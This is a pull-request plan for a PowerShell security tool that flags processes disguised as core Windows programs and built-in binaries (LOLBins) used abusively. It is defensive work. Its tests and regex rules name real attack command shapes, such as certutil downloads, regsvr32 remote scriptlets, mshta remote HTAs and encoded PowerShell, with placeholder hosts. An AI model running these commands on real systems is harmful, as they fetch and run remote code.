# PR 023: indicators, name and command line

**Status:** 📝 Planned and self-reviewed (§11); not implemented yet
**Branch:** `pr/023-indicators-name-command-line`, merging into `epic/03-indicators-verdicts`
**Phase:** 3 (Epic 03), wave 2 with PRs 022, 024, 025, 026
**Depends on:**
- PR 021 (planned against branch `pr/021-rule-files-loader`, not merged when this was written): `ConvertTo-BkIndicator -Id -Category -Severity -Reason [-Detail]`; `Get-BkRuleSet` (no parameters, returns `BloatKiller.RuleSet`); rule shapes `RuleSet.CoreProcesses` (`BloatKiller.CoreProcess { Name; Folders }`, folders expanded, no trailing `\`) and `RuleSet.Lolbins` (`BloatKiller.LolbinRule { Id; Binary (string[]); ArgumentPattern ([regex], IgnoreCase); Reason }`); `Data/lolbins.json` (7 starter entries, Ids `powershell-encoded`, `mshta-remote-script`, `rundll32-javascript`, `rundll32-user-writable-dll`, `regsvr32-remote-or-scriptlet`, `certutil-download`, `script-host-from-temp`); `New-BkFakeRuleSet -CoreProcesses -Lolbins`; `New-BkFakeContext -Rules`. 021's review fix pass (en/em dash prefixes in `lolbins.json`) is expected to be merged; **plan sync checks it** (§2.3).
- Merged: the card (PR 016): `Kind`, `Item` (process `Path`, `CommandLine`; service `ExecutablePath`, `Arguments`; startup `ExecutablePath`, `Arguments`; task `Actions[]` `Type`, `ExecutablePath`, `Arguments`), `File` (`Path`, `SignatureStatus`), `StartMethods.ProgramFiles`, `Processes[].Process`; `Split-BkCommandLine`, `ConvertTo-BkWindowsPath` (helpers).
**Parallel wave:** implemented in its own worktree at the same time as 022, 024-026. **No code or test file is shared with any other wave PR**; this is the only wave PR that touches `Data/lolbins.json`. The tests/Shared builders are only read. Only the release chores overlap.
**Goal:** name masquerading (a core Windows name in the wrong folder, or a near miss of one) and abused built-in programs (LOLBins) on the item's command lines.

> **Read-only.** Nothing here reads your computer. The only file read for real is the module's own `lolbins.json`, to prove its patterns on made-up command lines.

---

## 1. Pieces

| Function | Reads | Returns |
|---|---|---|
| `Get-BkEditDistance -Left -Right` (Helper) | two names | `[int]`: optimal string alignment distance (insert, delete, replace, swap two neighbours), ignoring case |
| `Get-BkMasqueradeIndicator` | the item's program paths (below), `Card.File`, `Context.Rules.CoreProcesses` | `Masquerade.WrongFolder`, `Masquerade.NearMiss` |
| `Get-BkLolbinIndicator` | the item's command lines (below), `Context.Rules.Lolbins` | `Lolbin.KnownAbuse` |

**Family contract (identical in PRs 022-026; PR 027 calls every family the same way):**
- `Get-Bk<Family>Indicator -Card <BloatKiller.InfoCard> -Context <BloatKiller.IndicatorContext>`; both mandatory `[psobject]`; `[CmdletBinding()]`, `[OutputType('BloatKiller.Indicator')]`, in `Private/Enrich/Indicators/`. A family that doesn't read `-Context` suppresses `PSReviewUnusedParameter` for it, justification "Every indicator family takes -Card and -Context, so Get-BkIndicators (PR 027) calls them alike" (precedent: `Invoke-BloatScan`).
- Returns zero or more `BloatKiller.Indicator`, built only with `ConvertTo-BkIndicator`, `Id` prefixed with the family name, in the order of the table above. **At most one indicator per `Id` per card** (20 copies of one program give one indicator, the evidence in `Detail`), so PR 027's score can't grow with the copy count.
- A part that is missing (`$null`, not read) gives nothing for the checks that need it ("not checked" is derived by PR 027, PR 021 §2.5). An **empty `Context.InstalledPrograms` means the owner list wasn't read**: checks that need "no installed owner" give nothing.
- Reads only the card and the context: no adapter, no disk or registry, no `Get-Date` (`Context.Now` instead). Environment variables may be read, as `Get-BkOrigin` does.
- Trusts the card's real shape (PR 016); `Card.Kind` is `Process`, `Service`, `StartupItem` or `ScheduledTask`.
- Tests in `tests/Unit/Private/Enrich/Indicators/`; they dot-source `New-BkFakeScanItem.ps1`, `New-BkFakeCard.ps1`, `New-BkFakeRuleSet.ps1`, `New-BkFakeContext.ps1` and **never edit them**. `New-BkFakeCard`'s parts lack some real fields (`File.IsOSBinary`, `File.SignerSubject`, the process's `Path`, `StartTime`, `ParentProcessId`): a test adds what its family reads with `Add-Member -Force` in a small builder inside its own test file.

## 2. Rules

Lines marked **(anchor)** are written verbatim: they are the gate-runner's mutation targets (§5).

### 2.1 `Get-BkEditDistance`
Optimal string alignment (Levenshtein plus swapping two neighbouring letters, so `scvhost` is 1 from `svchost`). Both inputs lower-cased with `ToLowerInvariant()`. Empty or `$null` counts as `''`. Pure; no limit parameter (names are short).
```powershell
if ($i -gt 1 -and $j -gt 1 -and $a[$i - 1] -eq $b[$j - 2] -and $a[$i - 2] -eq $b[$j - 1]) {    # (anchor B1: the swap step)
```

### 2.2 `Get-BkMasqueradeIndicator`
**Program paths** (a fake `svchost.exe` is a "host program" by name, so `Card.File` is `$null` for it: paths must come from more than `File`): `Card.StartMethods.ProgramFiles`, plus for a service its `Item.ExecutablePath` (a service with a `ServiceDll` lists only the DLL in `ProgramFiles`, and a fake `svchost.exe` would be its executable), plus each `Card.Processes[].Process.Path`. Cleaned with `ConvertTo-BkWindowsPath`; only full paths (containing `\`); each once, ignoring case.
```powershell
if ($Card.Kind -eq 'Service') { $paths += $Card.Item.ExecutablePath }  # (anchor B6)
```

For each path, its **base name** is the file name without its last extension, lower-cased:
```powershell
$base = ($leaf -replace '\.[^.]*$', '').ToLowerInvariant()             # (anchor B2)
```
- **`Masquerade.WrongFolder`** (Malicious, **High**): the base name equals a core process's base name (`svchost.exe` → `svchost`; so `svchost.scr` and `SVCHOST.EXE` count) and the full path is not one of that core process's expected paths (`<folder>\<Name>` for each of its `Folders`). A file *in a subfolder* of System32 is not in System32. Reason: "Has the name of a core Windows process (`<Name>`) but is not in its folder." Detail: the path and the expected folders.
```powershell
$expected = @($core.Folders | ForEach-Object { '{0}\{1}' -f $_.TrimEnd('\'), $core.Name })
if ($expected -notcontains $path) {                                      # (anchor B3)
```
- **`Masquerade.NearMiss`** (Malicious): the base name is **not** a core base name, is at least 5 characters long, and is exactly 1 from a core base name (`scvhost`, `lsasss`, `expl0rer`). 1, not 2: `iexplore` is 2 from `explorer`. Severity **High**, or **Medium** when the path is `Card.File.Path` and `File.SignatureStatus` is `Valid` (a validly signed vendor file such as `service.exe` near `services`):
```powershell
$severity = if ($path -eq $filePath -and $Card.File.SignatureStatus -eq 'Valid') { 'Medium' } else { 'High' }    # (anchor B7)
``` Reason: "Its name is one letter away from the core Windows process `<Name>`." Detail: the path.
```powershell
$minimumLength = 5                                                      # (anchor B4)
if ((Get-BkEditDistance -Left $base -Right $coreBase) -eq 1) {          # (anchor B5)
```
Reads `Context.Rules.CoreProcesses` only; nothing when the list is empty.

### 2.3 `Get-BkLolbinIndicator`
**Command lines**, each as a program and its arguments:

| Source | Program | Arguments |
|---|---|---|
| a process item, and every `Card.Processes[].Process` | `Split-BkCommandLine` of `CommandLine` (skipped when `$null`) | its `Arguments` |
| a service item | `Item.ExecutablePath` | `Item.Arguments` |
| a startup item | `Item.ExecutablePath` | `Item.Arguments` |
| a task item | each action with `Type -eq 'Exec'`: `ExecutablePath` | its `Arguments` |

```powershell
$actions = @($Card.Item.Actions) | Where-Object { $null -ne $_ -and $_.Type -eq 'Exec' }    # (anchor C3)
foreach ($copy in @($Card.Processes)) {                                 # (anchor C4)
```
Each distinct (program, arguments) pair once. The program's file name, ignoring case; a name without an extension gets `.exe` (a Run key may say `powershell -enc ...`):
```powershell
if ($leaf -notmatch '\.') { $leaf += '.exe' }                           # (anchor C1)
if ($rule.Binary -contains $leaf -and $rule.ArgumentPattern.IsMatch([string]$arguments)) {    # (anchor C2)
```
One **`Lolbin.KnownAbuse`** (Malicious, **High**) per card when any rule matches: Reason is the matched rules' `Reason`s (distinct, in rule-file order, joined by a space); Detail lists `<rule Id>: <program> <arguments>` for each match, joined by `; `. A host program with harmless arguments gives nothing. Reads `Context.Rules.Lolbins` only.

**`lolbins.json` (data, owned by this PR in wave 2):** PR 021 proved only that each pattern compiles; this PR proves each on real-shaped command lines and tightens one:
- `script-host-from-temp`: `\\Temp\\[^\s"]*\.(vbs|vbe|js|jse|wsf)` misses a quoted script path with a space after `Temp\` (`"C:\Users\John Smith\AppData\Local\Temp\my script.vbs"`). New pattern: `\\Temp\\[^"]*?\.(vbs|vbe|jse|js|wsf)\b` (**anchor D1**; `\b` keeps `.json` out).
- **Plan sync (done 2026-12-17: the dash fix landed in PR 021, so this PR does NOT touch the dash class):** if the merged `powershell-encoded` pattern does not accept an en or em dash before the switch (PowerShell does: `–enc`), this PR adds `\u2013\u2014` to its `[-/]` class (JSON stays ASCII: `\u` escapes). The test exists either way.
- No other entry changes; the file stays ASCII and loads through `Get-BkRuleSet` (its own tests, PR 021, still pass).

## 3. Files

| File | Change |
|---|---|
| `src/BloatKiller/Private/Helpers/Get-BkEditDistance.ps1` | new |
| `src/BloatKiller/Private/Enrich/Indicators/Get-BkMasqueradeIndicator.ps1` | new (new folder) |
| `src/BloatKiller/Private/Enrich/Indicators/Get-BkLolbinIndicator.ps1` | new |
| `src/BloatKiller/Data/lolbins.json` | one pattern tightened (§2.3); maybe the dash class |
| `tests/Unit/Private/Helpers/Get-BkEditDistance.Tests.ps1` | new |
| `tests/Unit/Private/Enrich/Indicators/Get-BkMasqueradeIndicator.Tests.ps1` | new (new folder) |
| `tests/Unit/Private/Enrich/Indicators/Get-BkLolbinIndicator.Tests.ps1` | new |

7 files (1 data), 3 new functions.

## 4. Out of scope
- A protected **name** that is not a core process (`fakeshield.exe` copied to Temp): PR 026 lets it fall through; an indicator for it is a candidate for PR 027's plan (noted there).
- Adding folders to `CoreProcesses` (for example 32-bit `explorer.exe` in SysWOW64): a data edit in `protected.json` if your test shows one.
- New LOLBin entries (PLAN §4.3's list is what 021 shipped).

## 5. Tests, written first

Steps, in order:
1. `Get-BkEditDistance` tests, then the helper.
2. `Get-BkMasqueradeIndicator` tests (fake rule set with the default core processes plus `explorer.exe`), then the function.
3. `Get-BkLolbinIndicator` tests on the fake rule set, then the function.
4. The shipped-rules context (real `Get-BkRuleSet` in `InModuleScope`: reads the module's own files): the new script-host case fails; tighten `lolbins.json`; green.
5. Both shells, linter.

| Area | Checks |
|---|---|
| Edit distance | `svchost`/`svchost` 0; `scvhost`/`svchost` 1 (swap); `lsasss`/`lsass` 1; `expl0rer`/`explorer` 1; `iexplore`/`explorer` 2; `SVCHOST`/`svchost` 0; `''`/`abc` 3; `$null`/`ab` 2 |
| WrongFolder | `C:\Windows\System32\svchost.exe` and `C:\Windows\SysWOW64\svchost.exe` nothing; `C:\WINDOWS\system32\SVCHOST.EXE` nothing; `C:\Users\Someone\AppData\Local\Temp\svchost.exe` High; `C:\Windows\System32\Fake\svchost.exe` High; `C:\ProgramData\svchost.scr` High; a process card for the Temp copy with `File` `$null` (host) still High; a service with a `ServiceDll` and `ExecutablePath` `C:\Users\Public\svchost.exe` High |
| NearMiss | `scvhost.exe`, `lsasss.exe`, `expl0rer.exe` High; `sms.exe` nothing (short); `iexplore.exe` nothing (2 away); `smss.exe` in place: nothing; `service.exe` as `Card.File` signed `Valid` → Medium; same unsigned → High; three near-miss copies → one indicator |
| Masquerade, nothing to judge | empty `CoreProcesses`; no full path (bare `svchost.exe`) |
| LOLBin sources | the fake `-enc` rule fires on: a process `CommandLine`, a service `ExecutablePath`+`Arguments`, a startup item, a task's `Exec` action; a task `ComHandler` action is ignored; a running copy of a startup card |
| LOLBin matching | `powershell -enc AAAA` (no `.exe`) fires; `"C:\Windows\System32\WindowsPowerShell\v1.0\PowerShell.EXE" -enc A` fires (quotes, case); `powershell.exe -File C:\Fake\a.ps1` nothing; `CommandLine` `$null` nothing; two rules matching → one indicator, both Ids in Detail, both reasons; the same command on the item and its running copy → listed once |
| Shipped rules (real `lolbins.json`) | each entry fires on its real-shaped line and stays quiet on its harmless twin: `-NoProfile -enc SQBFAFgA`, `-EncodedCommand`, `-e`, `-ec`, `/enc`, `[char]0x2013 + 'enc'` fire; `-ExecutionPolicy Bypass -File x.ps1` doesn't. `mshta https://example.invalid/a.hta` vs `mshta "C:\Program Files\FakeVendor\help.hta"`. `rundll32 javascript:"\..\mshtml,RunHTMLApplication"` and `rundll32 C:\Users\Someone\AppData\Local\Temp\a.dll,Run` vs `rundll32 shell32.dll,Control_RunDLL`. `regsvr32 /s /n /u /i:https://example.invalid/a.sct scrobj.dll` vs `regsvr32 /s "C:\Program Files\FakeVendor\x.dll"`. `certutil -urlcache -split -f https://example.invalid/a a.exe` vs `certutil -hashfile x SHA256`. `wscript C:\Users\Someone\AppData\Local\Temp\a.vbs` and `wscript "C:\Users\John Smith\AppData\Local\Temp\my script.vbs"` vs `wscript "C:\Program Files\FakeVendor\logon.vbs"` and `cscript C:\Temp\data.json` |

### Edge cases and the mutations the gate-runner should try
Pass or fail per mutation only.

| # | Edge case | File | Exact text | Replacement | Caught by |
|---|---|---|---|---|---|
| 1 | `scvhost` (swapped letters) is a near miss | `src/BloatKiller/Private/Helpers/Get-BkEditDistance.ps1` | `if ($i -gt 1 -and $j -gt 1 -and` | `if ($false -and $i -gt 1 -and $j -gt 1 -and` | `tests/Unit/Private/Helpers/Get-BkEditDistance.Tests.ps1` |
| 2 | Name compared without its extension | `src/BloatKiller/Private/Enrich/Indicators/Get-BkMasqueradeIndicator.ps1` | `$base = ($leaf -replace '\.[^.]*$', '').ToLowerInvariant()` | `$base = $leaf.ToLowerInvariant()` | `tests/Unit/Private/Enrich/Indicators/Get-BkMasqueradeIndicator.Tests.ps1` |
| 3 | Folders compared ignoring case | same | `if ($expected -notcontains $path) {` | `if ($expected -cnotcontains $path) {` | same |
| 4 | Short names one letter off aren't flagged | same | `$minimumLength = 5` | `$minimumLength = 3` | same |
| 5 | Only one letter off (`iexplore` is fine) | same | `-Right $coreBase) -eq 1) {` | `-Right $coreBase) -le 2) {` | same |
| 6 | A fake svchost as a service's executable | same | `if ($Card.Kind -eq 'Service') { $paths += $Card.Item.ExecutablePath }` | deleted | same |
| 7 | Signed vendor near-miss is Medium | same | `-and $Card.File.SignatureStatus -eq 'Valid') { 'Medium' }` | `-and $Card.File.SignatureStatus -eq 'Valid') { 'High' }` | same |
| 8 | `.exe` optional on a command | `src/BloatKiller/Private/Enrich/Indicators/Get-BkLolbinIndicator.ps1` | `if ($leaf -notmatch '\.') { $leaf += '.exe' }` | deleted | `tests/Unit/Private/Enrich/Indicators/Get-BkLolbinIndicator.Tests.ps1` |
| 9 | Program name ignoring case | same | `if ($rule.Binary -contains $leaf` | `if ($rule.Binary -ccontains $leaf` | same |
| 10 | Task actions are checked | same | `$actions = @($Card.Item.Actions) \| Where-Object { $null -ne $_ -and $_.Type -eq 'Exec' }` | `$actions = @()` | same |
| 11 | Running copies are checked | same | `foreach ($copy in @($Card.Processes)) {` | `foreach ($copy in @()) {` | same |
| 12 | Quoted Temp script with a space | `src/BloatKiller/Data/lolbins.json` | `\\\\Temp\\\\[^\"]*?\\.(vbs\|vbe\|jse\|js\|wsf)\\b` (as written in the JSON) | the old `\\\\Temp\\\\[^\\s\"]*\\.(vbs\|vbe\|js\|jse\|wsf)` | `tests/Unit/Private/Enrich/Indicators/Get-BkLolbinIndicator.Tests.ps1` |

## 6. Release chores (main session, at merge)
- `BloatKiller.psd1`: version per the wave's merge order. No export change.
- `CHANGELOG.md`: "Indicator checks for programs named like core Windows processes in the wrong folder or one letter off, and for built-in programs used in known abusive ways (`lolbins.json`, one pattern fixed for quoted Temp paths). Not used by any command yet (PR 027)."
- `README.md`, `PLAN.md`: nothing.

---

## 11. Plan review (self-review with `gstack-plan`, per docs/WORKFLOW.md)

### Scope challenge
- **Already exists:** `CoreProcesses` and `Lolbins` arrive parsed and compiled (PR 021); `Split-BkCommandLine` splits command lines; the card already lists program files with hosts and running copies. No edit-distance code exists in the module.
- **Minimum:** the outline's three functions. The `lolbins.json` fix is the outline's "PR 023 owns the tests that prove each pattern ... and may tighten them" (PR 021 §2.3).
- **Size:** 7 files (1 data), 3 functions: under the 8-file line.
- **Distribution:** the data file ships in the module folder as before.

### 1. Architecture
No new boundary beyond the family contract (PR 022 §11 compares its two shapes). The one design question here is where the masquerade check gets its paths:

| | A (plan): program files with hosts + service executable + running copies | B: `Card.File.Path` only |
|---|---|---|
| fake `svchost.exe` in Temp | caught (hosts are in `ProgramFiles`, copies have `Path`) | missed: `File` is `$null` for a host name |
| Interface | same `-Card -Context` | same |

**Pick: A**; B would miss the PLAN's own example.

**Red flags:**
- *Hand-synced list:* the core names live once, in `protected.json` (PR 021); this PR derives expected paths from them and keeps no copy. The shells listed by PR 024 (Office starting `cmd`, `powershell`...) are a different list for a different question (what a document app shouldn't start); not merged.
- *Information leakage:* the rule that a bare program name means `.exe` is also in `Resolve-BkExecutablePath`; that helper searches the disk, which an indicator must not, so the one-line rule is repeated, not called. Noted in the help.
- *Duplicated code check:* the "which command line does each kind have" mapping is new (no helper has it). `Get-BkProgramFile` maps kinds to *files*, not command lines; not merged.
- Shallow module, temporal decomposition, pass-through, split ownership, importable internals: none.

**Security:** a false "clean" on a masquerade would hide the worst case (outline §1). Handled: three path sources, case and extension rules, each with a test and a mutation. A false "malicious" on a real Windows file: in-place core files give nothing (tests), and the near-miss threshold excludes `iexplore` and short names.
**Realistic failure:** management tools (Intune, SCCM) run `powershell -EncodedCommand` from tasks. Such a card gets `Lolbin.KnownAbuse` High and so Suspicious from PR 027, but such programs are usually also protected, and protected wins in PR 027. Listed as a known limit for the handoff.

### 2. Code quality
| Severity | Finding | Change to plan |
|---|---|---|
| High | a fake svchost has no `File` (host by name) | paths from `ProgramFiles`, service executable and running copies |
| High | distance 2 flags `iexplore.exe` as near `explorer` | distance exactly 1, min length 5 |
| Medium | Levenshtein gives 2 for `scvhost` | optimal string alignment (swap counts as 1) |
| Medium | `svchost.scr` would escape a full-name compare | base names without extension |
| Medium | quoted Temp scripts with spaces escaped the shipped pattern | `lolbins.json` tightened, test on the real file |
| Low | several rules matching gave several same-Id indicators | one `Lolbin.KnownAbuse`, all matches in Detail |
| Low | `service.exe` (vendor) one letter from `services` | Medium when validly signed; listed as a limit |

### 3. Tests
Every branch in §2 has a row in §5 and the anchors have mutations. The shipped-rules table proves each real entry both ways (fires, stays quiet), with made-up `example.invalid` addresses. Expected distances are worked by hand from the definition, not from the code.

### 4. Performance
Per card: a few paths × 15 core names × an edit distance on names under 20 letters (a few hundred cell updates each), and a few command lines × 7 regexes. Well under a millisecond per card; ~600 rows in PR 030 stay under a second. No caching.

---

## Decisions made for you
| Decision | Why | Reverse at the epic test by |
|---|---|---|
| Indicators say how bad, never points (outline §1) | | |
| Near miss: exactly 1 edit (swaps count as 1), names of 5+ letters | catches `scvhost`, `lsasss`, `expl0rer`; spares `sms.exe`, `iexplore.exe` | another threshold |
| A core name with another extension (`svchost.scr`) is WrongFolder | the extension is part of the disguise | |
| Near miss of a validly signed file is Medium, not High | a vendor's own `service.exe` shouldn't read as Suspicious on its own | |
| Every LOLBin match is High, one indicator per card | PLAN §4.3 lists them as malicious; one Id keeps the score per card | a per-rule severity field (would change PR 021's file shape) |
| `lolbins.json` script-host pattern tightened for quoted paths with spaces | it missed a common real shape | |

## 12. PR review

(empty until the PR is reviewed)

---

**Usage:**
